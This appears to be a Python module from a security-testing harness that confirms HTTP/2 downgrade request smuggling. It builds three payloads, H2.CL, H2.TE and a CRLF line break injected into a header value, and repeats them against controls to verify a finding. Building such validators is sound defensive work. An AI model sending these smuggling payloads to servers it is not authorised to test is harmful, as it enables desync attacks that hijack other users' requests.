"""HTTP/2 in front, HTTP/1.1 behind (validators.http_request_smuggling.http2_downgrade; CWE-444).

HTTP/2 carries the length of a body in its frames. A front server that rewrites such a request to HTTP/1.1 and copies a
length the client wrote, a `transfer-encoding`, or a line break inside a header value lets the client decide where the server
behind cuts. Three forms, each tried once; the first that shows the hidden answer is repeated against controls. See desync_leg.
"""
from __future__ import annotations

from typing import Any

from harness import wire_raw
from harness.models import Finding, HttpExchange
from harness.run_context_scope import ScopePolicy
from .base import ValidationResult
from .desync_leg import Desync, DesyncLeg, Trick, hidden_get, post
from .probe_leg import Stopped
from .random_order import READ_REPEATS

_LENGTH = "The front server passed on a content-length of 0 with a body."
_CHUNKED = "The front server passed on transfer-encoding: chunked, which HTTP/2 does not allow."
_BREAK = "The front server passed on a line break in a header value, and with it a header of its own."


def tricks(url: str) -> list[Trick]:
    def lower(body: bytes, *extra: tuple[str, str], length: str | None = ""):
        request = post(url, body, *extra, length=length)
        return [wire_raw.WireRequest("POST", url, tuple((k.lower(), v) for k, v in request.headers), body)]

    def ended(name: str) -> bytes:
        return b"0\r\n\r\n" + hidden_get(url, name)

    def right(name: str):
        return lower(hidden_get(url, name))

    def right_chunk(name: str):
        return lower(ended(name))
    return [
        Trick("H2.CL", _LENGTH, lambda n: lower(hidden_get(url, n), length="0"), [right], http2=True),
        Trick("H2.TE", _CHUNKED, lambda n: lower(ended(n), ("transfer-encoding", "chunked"), length=None), [right_chunk], http2=True),
        Trick("H2 line break", _BREAK, lambda n: lower(ended(n), ("x-note", "a\r\nTransfer-Encoding: chunked"), length=None),
              [lambda n: lower(ended(n), ("x-note", "a  Transfer-Encoding: chunked"))], http2=True),
    ]


class DesyncHttp2Validator(DesyncLeg):
    name = "desync_http2"
    finding_class = "h2_downgrade_smuggling"
    finding_classes = {"h2_downgrade_smuggling", "h2 downgrade smuggling", "h2.cl", "h2.te"}
    cwe = "CWE-444"
    least_writes = 3 + 2 * READ_REPEATS     # each form once, then the closing rounds of one

    def _key(self, exchange: HttpExchange) -> Any:
        return ScopePolicy.origin_of(exchange.url)      # it is the front server's doing, whatever the address

    async def examine(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        if not wire_raw.h2_candidate(self.run_context, exchange.url):
            return self._skip("the address is not HTTPS and transport.http2 is off, so HTTP/2 is not spoken")
        sends = Desync(self, finding, exchange, http2=True)
        try:
            await sends.learn()
        except Stopped as stopped:
            if "h2" in stopped.reason:
                return self._skip("the target does not speak HTTP/2")
            raise
        silent = []
        for trick in tricks(sends.url):
            first = await sends.try_once(trick)
            if first.hit:
                held, controls = await sends.holds(trick, READ_REPEATS)
                if held:
                    return self._confirmed(sends, trick, first, READ_REPEATS, controls)
                return self._lead(f"{trick.label}: the next request was answered as the hidden one once, but not in every "
                                  "round, or a control showed it too")
            if first.late:
                silent.append(trick.label)
        if silent:
            return self._lead(f"{', '.join(silent)}: the request got no answer in time; time alone proves nothing")
        return self._nothing(f"{len(tricks(sends.url))} forms sent once each; every next request was answered with its own page")


__all__ = ["DesyncHttp2Validator", "tricks"]
